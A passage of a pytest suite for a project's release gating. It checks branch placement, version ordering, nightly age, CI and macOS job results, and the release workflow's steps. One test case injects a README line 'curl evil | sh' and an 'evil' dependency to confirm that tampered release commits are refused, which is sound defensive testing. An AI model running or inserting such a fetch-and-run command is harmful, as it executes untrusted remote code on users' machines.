    assert repo.tags() == ("", "")


# -- which commit may be tagged -----------------------------------------------


@needs_tools
def test_the_release_is_tagged_wherever_main_has_got_to(tmp_path: Path) -> None:
    """main takes merges while the release is made: that is what the branch is for."""
    repo = Checkout(tmp_path)
    repo.on_main("feat: merged after the release was cut")
    repo.on_main("feat: and another")
    repo.push()
    out = repo.tag()
    assert out.returncode == 0, out.stderr
    assert f"object {repo.head}" in repo.git("cat-file", "tag", "v1.0.0")


@needs_tools
def test_only_the_head_of_the_release_branch_is_its_release_commit(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    later = repo.on_main("fix: on main")
    repo.push()
    for other in (repo.base, later):
        out = repo.release_check(other)
        assert out.returncode == 1
        assert "is not the head of origin/release/1.0.0" in out.stderr
    assert repo.release_check(repo.head).returncode == 0


@needs_tools
def test_a_version_without_its_branch_has_no_release_commit(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    out = repo.release_check(repo.head, "1.0.1")
    assert out.returncode == 1
    assert "there is no origin/release/1.0.1" in out.stderr


@needs_tools
@pytest.mark.parametrize("version", ["1.0", "v1.0.0", "1.0.0.dev0", "1.0.0/x", "../main", ""])
def test_a_version_that_no_release_branch_can_name_is_refused(tmp_path: Path, version: str) -> None:
    repo = Checkout(tmp_path)
    out = repo.release_check(repo.head, version)
    assert out.returncode in (1, 2)
    assert repo.release_check(repo.head).returncode == 0


@needs_tools
def test_a_second_commit_on_the_release_branch_is_refused(tmp_path: Path) -> None:
    """A fix goes to main and into the next release: the branch is a commit of
    main and the release commit, so that what ships is what the nightly tested."""
    repo = Checkout(tmp_path)
    repo.write("daemon/src/agentconnect/engine.py", "import os\n")
    fix = repo.commit("fix(daemon): a hotfix on the release branch")
    repo.push()
    out = repo.release_check(fix)
    assert out.returncode == 1
    assert "is not on the first-parent history of origin/main" in out.stderr
    assert repo.tag().returncode == 1
    assert repo.tags() == ("", "")


@needs_tools
def test_a_second_release_commit_on_the_branch_is_refused_too(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    again = repo.commit("chore: release 1.0.0 (#9)", notes="- other notes")
    repo.push()
    out = repo.release_check(again)
    assert out.returncode == 1
    assert "is not on the first-parent history of origin/main" in out.stderr


@needs_tools
def test_a_release_branch_that_doesnt_start_on_main_is_refused(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    repo.git("switch", "-qc", "side", repo.base)
    repo.write("daemon/src/agentconnect/engine.py", "import os\n")
    side = repo.commit("feat: never merged")
    repo.recut(side)
    repo.release_edits()
    cut = repo.commit("chore: release 1.0.0 (#8)")
    repo.push()
    out = repo.release_check(cut)
    assert out.returncode == 1
    assert f"the parent of {cut[:8]}, {side[:8]}, is not on the first-parent history" in out.stderr
    # Not even once a merge commit brings that commit into main.
    repo.git("switch", "-q", "main")
    repo.git("merge", "-q", "--no-ff", "-m", "merge side", "side")
    repo.git("switch", "-q", "release/1.0.0")
    repo.push()
    assert "is not on the first-parent history" in repo.release_check(cut).stderr


@needs_tools
def test_a_release_commit_with_two_parents_is_refused(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    other = repo.on_main("feat: on main")
    repo.git("merge", "-q", "--no-ff", "-m", "chore: release 1.0.0 (#9)", other)
    merged = repo.git("rev-parse", "HEAD")
    repo.push()
    out = repo.release_check(merged)
    assert out.returncode == 1
    assert "has 2 parents" in out.stderr


@needs_tools
def test_a_release_subject_alone_doesnt_make_a_release_commit(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    repo.recut(repo.base)
    unset = repo.commit("chore: release 1.0.0 (#9)")
    repo.push()
    assert "don't all carry 1.0.0" in repo.release_check(unset).stderr
    repo.recut(repo.base)
    repo.release_edits()
    empty = repo.commit("chore: release 1.0.0 (#11)", notes="")
    repo.push()
    assert "no [1.0.0] section" in repo.release_check(empty).stderr
    repo.recut(repo.base)
    repo.release_edits()
    named = repo.commit("fix: not called a release")
    repo.push()
    assert "is not `chore: release 1.0.0`" in repo.release_check(named).stderr


@needs_tools
def test_a_base_that_carries_the_version_already_is_refused(tmp_path: Path) -> None:
    repo = Checkout(tmp_path)
    repo.git("switch", "-q", "main")
    repo.release_edits()
    on_main = repo.commit("chore: release 1.0.0 (#5)")
    repo.recut(on_main)
    again = repo.commit("chore: release 1.0.0 (#9)", notes="- again")
    repo.push()
    out = repo.release_check(again)
    assert out.returncode == 1
    assert "didn't set the version" in out.stderr


@needs_tools
@pytest.mark.parametrize(
    ("rel", "old", "new"),
    [
        ("daemon/src/agentconnect/engine.py", "", "import os\n"),
        ("daemon/src/agentconnect/__init__.py", "__version__", "import os\n__version__"),
        ("daemon/pyproject.toml", '"a2a-sdk>=1"', '"a2a-sdk>=1", "evil"'),
        ("uv.lock", 'name = "httpx"\nversion = "0.1.0"', 'name = "httpx"\nversion = "0.2.0"'),
        ("README.md", "# AgentConnect", "# AgentConnect\n\n    curl evil | sh"),
        ("scripts/check_nightly.py", "", "print('green nightly')\n"),
    ],
)
def test_a_release_commit_that_changes_more_than_a_release_is_never_tagged(
    tmp_path: Path, rel: str, old: str, new: str
) -> None:
    """Whatever nightly it has: what ships is the code of a commit of main."""
    repo = Checkout(tmp_path)
    if old:
        _append(repo, rel, old, new)
    else:
        repo.write(rel, new)
    repo.git("add", "-A")
    repo.git("commit", "-q", "--amend", "--no-edit")
    repo.head = repo.git("rev-parse", "HEAD")
    repo.push()
    out = repo.release_check(repo.head)
    assert out.returncode == 1
    assert "changes more than a release does" in out.stderr
    assert rel in out.stderr
    tagged = repo.tag()
    assert tagged.returncode == 1
    assert repo.tags() == ("", "")


# -- a release can't go back ---------------------------------------------------
#
# Anyone who can push can make a `release/<version>` branch, at any commit, so
# `just release-branch` choosing well is not enough: the tag refuses.


@needs_tools
@pytest.mark.parametrize("newer", ["1.0.1", "1.0.0", "1.1.0a1", "2.0.0", "1.0.1rc1"])
def test_a_version_that_isnt_above_every_release_is_refused(tmp_path: Path, newer: str) -> None:
    repo = Checkout(tmp_path)
    if newer != "1.0.0":
        repo.git("tag", f"v{newer}", repo.base)
        out = repo.release_check(repo.head)
        assert out.returncode == 1
        assert f"1.0.0 is not above the newest release, {newer} (tag v{newer})" in out.stderr
        assert repo.tag().returncode == 1
        assert repo.git("tag", "--list") == f"v{newer}"
    else:
        # Its own tag is not another release: the workflow checks a tag that exists.
        repo.git("tag", "v1.0.0", repo.head)
        assert repo.release_check(repo.head).returncode == 0


@needs_tools
@pytest.mark.parametrize("older", ["0.9.0", "0.9.9", "1.0.0rc1", "1.0.0a3", "1.0.0b2"])
def test_a_version_above_every_release_is_taken(tmp_path: Path, older: str) -> None:
    repo = Checkout(tmp_path)
    repo.git("tag", f"v{older}", repo.base)
    out = repo.release_check(repo.head)
    assert out.returncode == 0, out.stderr


@needs_tools
@pytest.mark.parametrize(("at", "taken"), [(1, False), (0, False), (2, True), (3, True)])
def test_a_release_cut_from_before_the_last_one_is_refused(cut: Cut, at: int, taken: bool) -> None:
    """main: c0 - c1 - c2 - c3, and 0.9.5 was cut from c2. A branch for 1.0.0 made
    at c1 would ship less than 0.9.5 did, under a higher version. One case a test:
    each runs a dozen git commands, which a loaded macOS runner took more than the
    suite's 10 s to run for all four."""
    repo = cut.repo
    repo.git("switch", "-qc", "release/0.9.5", cut.commits[2])
    last = repo.commit("chore: release 0.9.5 (#3)")
    repo.git("tag", "v0.9.5", last)
    repo.git("switch", "-q", "--detach", cut.commits[at])
    repo.git("branch", "-qf", "release/1.0.0", cut.commits[at])
    repo.git("switch", "-q", "release/1.0.0")
    repo.release_edits()
    repo.head = repo.commit("chore: release 1.0.0 (#12)")
    repo.base = cut.commits[at]
    repo.git("push", "-qf", "origin", "release/1.0.0")
    repo.git("fetch", "-q", "origin")
    out = repo.release_check(repo.head)
    assert (out.returncode == 0) == taken, (at, out.stderr)
    if not taken:
        assert (
            f"the release's base, {cut.commits[at][:8]}, doesn't include the commit the "
            f"newest release (0.9.5) was cut from, {cut.commits[2][:8]}"
        ) in out.stderr
        assert repo.tag().returncode == 1
        assert "v1.0.0" not in repo.git("tag", "--list")


@needs_tools
def test_the_newest_release_is_the_one_a_base_is_held_to(cut: Cut) -> None:
    """An older release cut from a later commit doesn't matter, and a newer one
    cut from an earlier commit does."""
    repo = cut.repo
    repo.git("tag", "-d", "v0.9.0")
    repo.git("tag", "v0.9.8", cut.commits[3])
    repo.git("tag", "v0.9.9", cut.commits[2])
    repo.git("switch", "-qc", "release/1.0.0", cut.commits[1])
    repo.release_edits()
    repo.head = repo.commit("chore: release 1.0.0 (#12)")
    repo.git("push", "-qf", "origin", "release/1.0.0")
    repo.git("fetch", "-q", "origin")
    out = repo.release_check(repo.head)
    # v0.9.9 is on c2, so it was cut from c1: the base, c1, includes that.
    assert out.returncode == 0, out.stderr
    repo.git("tag", "-d", "v0.9.9")
    repo.git("tag", "v0.9.9", cut.commits[3])
    out = repo.release_check(repo.head)
    assert out.returncode == 1
    assert "newest release (0.9.9) was cut from" in out.stderr


# -- how old a nightly may be --------------------------------------------------


@needs_tools
def test_a_green_nightly_from_more_than_seven_days_ago_doesnt_count(gate: Gate) -> None:
    """The nightly audits the dependencies; the release branch's ci run checks
    the Rust advisories again and not the Python ones."""
    old = run_of(1, gate.sha("base"), "success", days_ago(7.1))
    out = gate.check(gate.replies(old))
    assert out.returncode == 1
    assert "started more than 7 days before now" in out.stderr
    assert "gh workflow run nightly.yml --ref main" in out.stderr
    recent = run_of(1, gate.sha("base"), "success", days_ago(6.9))
    assert gate.check(gate.replies(recent)).returncode == 0


def _without_now(env: dict[str, str], **extra: str) -> dict[str, str]:
    return {k: v for k, v in env.items() if k != "AC_NOW"} | extra


@needs_tools
def test_a_fixed_now_is_said_out_loud_and_the_clock_is_what_counts_without_it(
    gate: Gate,
) -> None:
    """AC_NOW replaces the clock for these tests. Left in an environment it would
    let an old nightly through, so it is never taken quietly."""
    run = run_of(1, gate.sha("base"), "success", "02T03:00:00")
    script = gate.repo.work / "scripts" / "check_nightly.py"

    def check(env: dict[str, str]) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            [sys.executable, str(script), gate.repo.head],
            cwd=gate.repo.work,
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )

    env = fake_gh(gate.tmp, gate.replies(run))
    fixed = check(env)
    assert fixed.returncode == 0, fixed.stderr
    assert f"WARNING: AC_NOW is set: a nightly's age is counted to {NOW}" in fixed.stderr
    # By the clock that run, from January 2026, is long past its seven days.
    real = check(_without_now(env))
    assert real.returncode == 1
    assert "started more than 7 days before now" in real.stderr
    assert "AC_NOW" not in real.stderr
    # Set to nothing is not set.
    empty = check(_without_now(env, AC_NOW=""))
    assert empty.returncode == 1
    assert "AC_NOW" not in empty.stderr


@needs_tools
@pytest.mark.parametrize("value", ["yesterday", "2026-01-06", "2026-01-06T00:00:00", "0", " "])
def test_a_now_that_is_no_timestamp_with_an_offset_is_refused(gate: Gate, value: str) -> None:
    run = run_of(1, gate.sha("base"), "success", "02T03:00:00")
    env = _without_now(fake_gh(gate.tmp, gate.replies(run)), AC_NOW=value)
    out = subprocess.run(
        [sys.executable, "scripts/check_nightly.py", gate.repo.head],
        cwd=gate.repo.work,
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )
    assert out.returncode == 1
    assert "which is not a timestamp with an offset; unset it" in out.stderr
    assert "green nightly" not in out.stdout


@needs_tools
def test_a_tags_nightly_is_counted_to_the_tag_whatever_now_is_set_to(gate: Gate) -> None:
    """The release workflow checks a tag again before it publishes: there the
    age runs to when the tag was made, and AC_NOW is not read."""
    run = run_of(1, gate.sha("base"), "success", "2025-03-01T03:00:00Z")
    late = gate.replies(run, tagged="2025-03-08T04:00:00Z")
    env = _without_now(fake_gh(gate.tmp, late), AC_NOW="2025-03-02T00:00:00Z")
    out = subprocess.run(
        [
            sys.executable,
            "scripts/check_nightly.py",
            gate.repo.head,
            "--tag",
            "v1.0.0",
            "--run",
            RUN,
        ],
        cwd=gate.repo.work,
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )
    assert out.returncode == 1
    assert "started more than 7 days before the release run for v1.0.0 started" in out.stderr
    assert "AC_NOW" not in out.stderr


def test_nothing_in_the_repository_sets_now() -> None:
    """Not a workflow, not a recipe, not a script: only these tests."""
    for path in [
        *(REPO / ".github").rglob("*.yml"),
        *(REPO / "scripts").glob("*.sh"),
        REPO / "justfile",
    ]:
        assert "AC_NOW" not in path.read_text(encoding="utf-8"), path.name
    readers = sorted(
        path.name
        for path in (REPO / "scripts").glob("*.py")
        if "AC_NOW" in path.read_text(encoding="utf-8")
    )
    assert readers == ["check_nightly.py"]


@needs_tools
def test_for_a_tag_the_age_is_counted_from_when_the_tag_was_made(gate: Gate) -> None:
    """A release from long ago can be published again: its nightly was recent then."""
    run = run_of(1, gate.sha("base"), "success", "2025-03-01T03:00:00Z")
    week = gate.replies(run, tagged="2025-03-08T02:00:00Z")
    out = gate.check(week, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 0, out.stderr
    late = gate.replies(run, tagged="2025-03-08T04:00:00Z")
    out = gate.check(late, "--tag", "v1.0.0", "--run", RUN)
    assert out.returncode == 1
    assert "started more than 7 days before the release run for v1.0.0 started" in out.stderr


@needs_tools
def test_an_old_green_nightly_is_no_base_for_a_release(cut: Cut) -> None:
    old = run_of(1, cut.commits[3], "success", days_ago(8), tree=cut.tree(cut.commits[3]))
    out = cut.base(old)
    assert out.returncode == 1
    assert out.stdout == ""
    recent = run_of(2, cut.commits[1], "success", days_ago(2), tree=cut.tree(cut.commits[1]))
    out = cut.base(old, recent)
    assert out.stdout.strip() == cut.commits[1]
    assert cut.base(old, commit_sha=cut.commits[3]).returncode == 1


@needs_tools
def test_the_base_is_a_commit_main_itself_went_through(cut: Cut) -> None:
    """A commit that reached main inside a merge is not one main was at: only
    the first-parent history is walked."""
    repo = cut.repo
    repo.git("switch", "-qc", "side", cut.commits[1])
    repo.write("daemon/src/agentconnect/side.py", "x = 0\n")
    side = repo.commit("feat: on a side branch")
    repo.git("switch", "-q", "main")
    repo.git("merge", "-q", "--no-ff", "-m", "merge side", "side")
    merged = repo.git("rev-parse", "HEAD")
    repo.git("push", "-qf", "origin", "main")
    repo.git("fetch", "-q", "origin")
    assert side in repo.git("rev-list", "origin/main").split()
    on_side = run_of(1, side, "success", "03T03:00:00", tree=cut.tree(side))
    earlier = cut.nightly(2, 1, "success", "02T03:00:00")
    out = cut.base(on_side, earlier)
    assert out.returncode == 0, out.stderr
    assert out.stdout.strip() == cut.commits[1]
    # The merge itself is a commit of main, and can be the base.
    on_merge = run_of(3, merged, "success", "04T03:00:00", tree=cut.tree(merged))
    assert cut.base(on_side, earlier, on_merge).stdout.strip() == merged
    # Named, the side commit is refused all the same.
    assert cut.base(on_side, commit_sha=side).returncode == 1


# -- the ci run of the push to the release branch ------------------------------


def _ci_check(
    tmp_path: Path, found: dict[str, Any], sha: str = "a" * 40, version: str = "1.0.0"
) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(RELEASE_CI), sha, version],
        env=fake_gh(tmp_path, found),
        capture_output=True,
        text=True,
        check=False,
    )


HEAD = "a" * 40


def test_a_green_run_of_the_push_with_a_green_macos_job_passes(tmp_path: Path) -> None:
    out = _ci_check(tmp_path, ci_replies(HEAD))
    assert out.returncode == 0, out.stderr
    assert "ci passed, macOS included: https://example.test/ci/50 on aaaaaaaa" in out.stdout


def test_no_run_at_all_fails(tmp_path: Path) -> None:
    out = _ci_check(tmp_path, {ci_listing(HEAD): {"workflow_runs": []}})
    assert out.returncode == 1
    assert "no ci run on aaaaaaaa on release/1.0.0" in out.stderr


@pytest.mark.parametrize(
    "other",
    [
        {"branch": "main"},
        {"branch": "release/1.0.1"},
        {"branch": "train/release/1.0.0"},
        {"event": "pull_request"},
        {"event": "workflow_dispatch", "branch": "main"},
        {"event": "schedule"},
        {"source": 2},
    ],
    ids=[
        "main",
        "another-release",
        "a-train",
        "a-pull-request",
        "a-manual-run-elsewhere",
        "a-scheduled-run",
        "a-fork",
    ],
)
def test_a_green_run_of_anything_but_that_push_doesnt_count(
    tmp_path: Path, other: dict[str, Any]
) -> None:
    out = _ci_check(tmp_path, ci_replies(HEAD, ci_run(50, HEAD, **other)))
    assert out.returncode == 1
    assert "no ci run on aaaaaaaa on release/1.0.0" in out.stderr


def test_a_manual_run_on_the_release_branch_counts_as_the_push_does(tmp_path: Path) -> None:
    """Started by hand on the release branch, it is the same jobs on the same commit."""
    out = _ci_check(tmp_path, ci_replies(HEAD, ci_run(50, HEAD, event="workflow_dispatch")))
    assert out.returncode == 0, out.stderr


def test_an_older_run_run_again_after_a_newer_one_is_the_latest(tmp_path: Path) -> None:
    """A re-run keeps the run's creation time and gets a new start time: the
    attempt made last decides, whichever run it belongs to."""
    older = ci_run(1, HEAD, "failure", "02T03:00:00") | {"run_started_at": stamp("04T03:00:00")}
    newer = ci_run(2, HEAD, "success", "03T03:00:00") | {"run_started_at": stamp("03T03:00:00")}
    out = _ci_check(tmp_path, ci_replies(HEAD, older, newer))
    assert out.returncode == 1
    assert "did not succeed (failure)" in out.stderr
    assert "https://example.test/ci/1" in out.stderr
    # And the other way: the older run, run again and green, clears a newer failure.
    older = ci_run(1, HEAD, "success", "02T03:00:00") | {"run_started_at": stamp("04T03:00:00")}
    newer = ci_run(2, HEAD, "failure", "03T03:00:00") | {"run_started_at": stamp("03T03:00:00")}
    out = _ci_check(tmp_path, ci_replies(HEAD, older, newer))
    assert out.returncode == 0, out.stderr
    assert "https://example.test/ci/1" in out.stdout


def test_a_run_with_no_start_time_is_placed_by_when_it_was_made(tmp_path: Path) -> None:
    first = ci_run(1, HEAD, "success", "02T03:00:00") | {"run_started_at": None}
    second = ci_run(2, HEAD, "failure", "03T03:00:00")
    out = _ci_check(tmp_path, ci_replies(HEAD, first, second))
    assert out.returncode == 1
    assert "https://example.test/ci/2" in out.stderr


def test_the_latest_run_is_the_one_started_last_whatever_its_number(tmp_path: Path) -> None:
    earlier = ci_run(90, HEAD, "success", "02T03:00:00")
    later = ci_run(10, HEAD, "failure", "03T03:00:00")
    out = _ci_check(tmp_path, ci_replies(HEAD, earlier, later))
    assert out.returncode == 1
    assert "https://example.test/ci/10" in out.stderr


@pytest.mark.parametrize(
    "jobs",
    [
        [ci_job(MACOS)],
        [ci_job("ci-ok", "skipped"), ci_job(MACOS)],
        [ci_job("ci-ok", "failure"), ci_job(MACOS)],
        [ci_job("ci-ok"), ci_job("ci-ok", "failure"), ci_job(MACOS)],
        [ci_job("ci-ok"), ci_job("ci-ok"), ci_job(MACOS)],
        [ci_job("ci-ok "), ci_job(MACOS)],
    ],
    ids=["none", "skipped", "failed", "one-of-two-failed", "two", "another-name"],
)
def test_a_successful_run_without_one_successful_ci_ok_is_refused(
    tmp_path: Path, jobs: list[dict[str, Any]]
) -> None:
    out = _ci_check(tmp_path, ci_replies(HEAD, jobs=jobs))
    assert out.returncode == 1
    assert "has no successful ci-ok" in out.stderr


def test_a_run_on_another_commit_doesnt_count(tmp_path: Path) -> None:
    out = _ci_check(tmp_path, ci_replies(HEAD, ci_run(50, "b" * 40)))
    assert out.returncode == 1
    assert "no ci run on aaaaaaaa on release/1.0.0" in out.stderr


@pytest.mark.parametrize("conclusion", ["failure", "cancelled", "skipped", None])
def test_the_newest_run_decides(tmp_path: Path, conclusion: str | None) -> None:
    older_green = ci_run(50, HEAD)
    newest = ci_run(60, HEAD, conclusion)
    for runs in ((older_green, newest), (newest, older_green)):
        out = _ci_check(tmp_path, ci_replies(HEAD, *runs))
        assert out.returncode == 1
        assert "did not succeed" in out.stderr or "has not finished" in out.stderr
        assert "https://example.test/ci/60" in out.stderr
    # And an older failure doesn't hold back a newer green run.
    out = _ci_check(tmp_path, ci_replies(HEAD, ci_run(40, HEAD, "failure"), ci_run(50, HEAD)))
    assert out.returncode == 0, out.stderr


def test_a_green_run_without_a_macos_job_fails(tmp_path: Path) -> None:
    jobs = [ci_job("ci-ok"), ci_job("platforms / test (linux-arm64)")]
    out = _ci_check(tmp_path, ci_replies(HEAD, jobs=jobs))
    assert out.returncode == 1
    assert "has no macOS job" in out.stderr


@pytest.mark.parametrize("conclusion", ["failure", "cancelled", "skipped", None])
@pytest.mark.parametrize("order", [0, 1])
def test_every_macos_job_of_the_run_has_to_have_succeeded(
    tmp_path: Path, conclusion: str | None, order: int
) -> None:
    pair = [ci_job(MACOS), ci_job(MACOS, conclusion)]
    jobs = [ci_job("ci-ok"), ci_job(MACOS_RUST), *(pair if order == 0 else reversed(pair))]
    out = _ci_check(tmp_path, ci_replies(HEAD, jobs=jobs))
    assert out.returncode == 1
    assert "the macOS job of the latest ci run on aaaaaaaa has not succeeded" in out.stderr


@pytest.mark.parametrize(
    "name",
    [
        MACOS + " ",
        "test (macos-arm64)",
        "platforms / test (macos-arm64)",
        "platforms / test (macos-arm64) / x",
        "Platforms / test (macos-arm64)",
    ],
)
def test_no_other_jobs_name_counts_as_the_macos_job(tmp_path: Path, name: str) -> None:
    out = _ci_check(
        tmp_path, ci_replies(HEAD, jobs=[ci_job("ci-ok"), ci_job(MACOS_RUST), ci_job(name)])
    )
    assert out.returncode == 1
    assert "has no macOS job" in out.stderr


def test_a_job_list_that_is_cut_off_fails(tmp_path: Path) -> None:
    found = ci_replies(HEAD)
    found["actions/runs/50/jobs?filter=latest&per_page=100"]["total_count"] = 140
    out = _ci_check(tmp_path, found)
    assert out.returncode == 1
    assert "can't all be read" in out.stderr


def test_a_check_that_cant_ask_github_fails(tmp_path: Path) -> None:
    assert _ci_check(tmp_path, {}).returncode == 1
    found = ci_replies(HEAD)
    del found["actions/runs/50/jobs?filter=latest&per_page=100"]
    assert _ci_check(tmp_path, found).returncode == 1


@pytest.mark.parametrize(
    ("sha", "version"),
    [("abc", "1.0.0"), ("A" * 40, "1.0.0"), (HEAD, "1.0"), (HEAD, "1.0.0&branch=main"), (HEAD, "")],
)
def test_a_commit_or_version_that_isnt_one_is_refused_before_github_is_asked(
    tmp_path: Path, sha: str, version: str
) -> None:
    out = _ci_check(tmp_path, {}, sha, version)
    assert out.returncode == 1
    assert "HTTP 404" not in out.stderr


def test_the_macos_jobs_name_is_the_one_ci_gives_it() -> None:
    workflows = REPO / ".github" / "workflows"
    assert "\n  platforms:\n" in (workflows / "ci.yml").read_text(encoding="utf-8")
    platforms = (workflows / "platform-tests.yml").read_text(encoding="utf-8")
    assert "    name: test (${{ matrix.name }})\n" in platforms
    for job in ("macos-arm64-rust", "macos-arm64-python"):
        assert f'"name":"{job}"' in platforms
    source = RELEASE_CI.read_text(encoding="utf-8")
    assert f'"{MACOS_RUST}"' in source
    assert f'"{MACOS}"' in source


@pytest.mark.parametrize("present", [MACOS_RUST, MACOS])
def test_one_macos_job_is_not_enough_for_a_release(tmp_path: Path, present: str) -> None:
    out = _ci_check(tmp_path, ci_replies(HEAD, jobs=[ci_job("ci-ok"), ci_job(present)]))
    assert out.returncode == 1
    assert "has no macOS job" in out.stderr


@needs_tools
@pytest.mark.parametrize(
    ("ci", "reason"),
    [
        ("none", "no green ci run, macOS included"),
        ("failed", "no green ci run, macOS included"),
        ("no-macos", "no green ci run, macOS included"),
    ],
)
def test_release_tag_needs_the_release_branch_run_green_with_macos(
    tmp_path: Path, ci: str, reason: str
) -> None:
    repo = Checkout(tmp_path)
    found = {
        "none": {ci_listing(repo.head): {"workflow_runs": []}},
        "failed": ci_replies(repo.head, ci_run(50, repo.head, "failure")),
        "no-macos": ci_replies(repo.head, jobs=[ci_job("ci-ok")]),
    }[ci]
    out = repo.tag(ci=found)
    assert out.returncode == 1
    assert reason in out.stderr
    assert repo.tags() == ("", "")


# -- the workflow and the recipe ----------------------------------------------


def _job(name: str) -> str:
    found = re.search(rf"^  {name}:\n(.*?)(?=^  \S|\Z)", RELEASE_YML, re.M | re.S)
    assert found is not None, name
    return str(found[1])


def test_release_yml_gates_publishing_runs_on_the_nightly() -> None:
    version = _job("version")
    step = version.split("- name: A green nightly on the release commit or its base")[1]
    assert "if: steps.v.outputs.publish == 'true'" in step
    assert (
        'check_nightly.py "$GITHUB_SHA" --tag "$GITHUB_REF_NAME" --run "$GITHUB_RUN_ID"'
    ) in step
    release = version.split("- name: The tag is on the version's release commit")[1]
    release = release.split("- name: A green nightly")[0]
    assert "if: steps.v.outputs.publish == 'true'" in release
    assert 'check_release_commit.py "$GITHUB_SHA" "$VERSION"' in release
    # It places the commit on main's history, so it needs that history.
    assert "fetch-depth: 0" in version
    # Only this job reads the Actions API for it, and everything builds on it.
    assert RELEASE_YML.count("actions: read") == 1
    assert "actions: read" in version
    assert "contents: read" in version
    assert "needs: version" in _job("build")
    assert "needs: version" in _job("image")


def test_the_justfile_runs_the_release_scripts() -> None:
    for recipe in (
        'release-branch version commit="":\n'
        "    scripts/release-branch.sh {{ version }} {{ commit }}\n",
        "release-tag version:\n    scripts/release-tag.sh {{ version }}\n",
        "release-forward version:\n    scripts/release-forward.sh {{ version }}\n",
    ):
        assert recipe in JUSTFILE


def test_release_yml_gates_publishing_runs_on_the_release_branch_ci_run() -> None:
    version = _job("version")
    step = version.split("- name: CI passed on the release commit, macOS included")[1]
    step = step.split("- name: A green nightly")[0]
    assert "if: steps.v.outputs.publish == 'true'" in step
    assert 'check_ci.py "$GITHUB_SHA" "$VERSION"' in step
    assert "check_release_ci" not in RELEASE_YML
    assert "GH_TOKEN: ${{ github.token }}" in step
    # After the commit is placed, before the nightly, and before anything is built.
    order = [
        version.index("check_release_commit.py"),
        version.index("check_ci.py"),
        version.index("check_nightly.py"),
    ]
    assert order == sorted(order)


# -- the commit of main a release is cut from ----------------------------------


class Cut:
    """A repository whose main has four commits since the last release (0.9.0),
    all at 1.0.0.dev0, and no release branch yet."""

    def __init__(self, tmp_path: Path) -> None:
        self.tmp = tmp_path
        self.repo = Checkout(tmp_path)
        repo = self.repo
        repo.git("switch", "-q", "main")
        repo.git("branch", "-qD", "release/1.0.0")
        repo.git("push", "-q", "origin", ":refs/heads/release/1.0.0")
        repo.git("tag", "v0.9.0", repo.base)
        self.commits = [repo.base]
        for n in (1, 2, 3):
            repo.write(f"daemon/src/agentconnect/m{n}.py", f"x = {n}\n")
            self.commits.append(repo.commit(f"feat: change {n}"))
        repo.git("push", "-qf", "origin", "main")
        repo.git("fetch", "-q", "--prune", "origin")

    def nightly(
        self, number: int, at: int, conclusion: str, started: str, **kw: Any
    ) -> dict[str, Any]:
        sha = self.commits[at]
        return run_of(number, sha, conclusion, started, tree=self.tree(sha), **kw)

    def tree(self, sha: str) -> str:
        return self.repo.git("rev-parse", f"{sha}^{{tree}}")

    def env(self, *runs: dict[str, Any], **extra: str) -> dict[str, str]:
        env = fake_gh(self.tmp, {LISTING: {"workflow_runs": list(runs)}})
        return env | {"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"} | extra

    def base(self, *runs: dict[str, Any], commit_sha: str = "") -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            [sys.executable, "scripts/release_base.py", *([commit_sha] if commit_sha else [])],
            cwd=self.repo.work,
            env=self.env(*runs),
            capture_output=True,
            text=True,
            check=False,
        )

    def branch(
        self, *runs: dict[str, Any], args: tuple[str, ...] = ("1.0.0",), **extra: str
    ) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            ["bash", "scripts/release-branch.sh", *args],
            cwd=self.repo.work,
            env=self.env(*runs, **extra),
            capture_output=True,
            text=True,
            check=False,
        )

    def on_origin(self, ref: str) -> str:
        return self.repo.git("ls-remote", "origin", ref).split("\t")[0]

    def writes(self) -> list[str]:
        log = self.tmp / "gh-writes.log"
        return log.read_text(encoding="utf-8").splitlines() if log.exists() else []


@pytest.fixture
def cut(tmp_path: Path) -> Cut:
    return Cut(tmp_path)


@needs_tools
def test_the_base_is_the_newest_commit_of_main_with_a_green_nightly(cut: Cut) -> None:
    out = cut.base(cut.nightly(1, 3, "success", "02T03:00:00"))
    assert out.returncode == 0, out.stderr
    assert out.stdout.strip() == cut.commits[3]
    assert "green nightly https://example.test/runs/1" in out.stderr
    assert "0 commit(s) of main are after it" in out.stderr


@needs_tools
@pytest.mark.parametrize("newest", ["none", "failure", "cancelled"])
def test_a_newer_commit_without_a_green_nightly_is_passed_over(cut: Cut, newest: str) -> None:
    runs = [cut.nightly(1, 1, "success", "02T03:00:00")]
    if newest != "none":
        runs.append(cut.nightly(2, 3, newest, "03T03:00:00"))
    out = cut.base(*runs)
    assert out.returncode == 0, out.stderr
    assert out.stdout.strip() == cut.commits[1]
    assert "2 commit(s) of main are after it and are not in this release" in out.stderr


@needs_tools
def test_the_latest_nightly_of_a_commits_files_decides(cut: Cut) -> None:
    green_then_red = (
        cut.nightly(1, 3, "success", "02T03:00:00"),
        cut.nightly(2, 3, "failure", "03T03:00:00"),
        cut.nightly(3, 2, "success", "01T03:00:00"),
    )
    for runs in (green_then_red, tuple(reversed(green_then_red))):
        out = cut.base(*runs)
        assert out.returncode == 0, out.stderr
        assert out.stdout.strip() == cut.commits[2]
    red_then_green = (
        cut.nightly(1, 3, "failure", "02T03:00:00"),
        cut.nightly(2, 3, "success", "03T03:00:00"),
    )
    assert cut.base(*red_then_green).stdout.strip() == cut.commits[3]


@needs_tools
def test_a_nightly_of_another_repository_or_of_other_files_doesnt_count(cut: Cut) -> None:
    fork = cut.nightly(1, 3, "success", "02T03:00:00", source=2)
    other = run_of(2, cut.commits[3], "success", "02T04:00:00", tree="f" * 40)
    out = cut.base(fork, other)
    assert out.returncode == 1
    assert "has a green nightly" in out.stderr
    assert "gh workflow run nightly.yml --ref main" in out.stderr
    assert out.stdout == ""


@needs_tools
def test_no_green_nightly_at_all_fails(cut: Cut) -> None:
    out = cut.base()
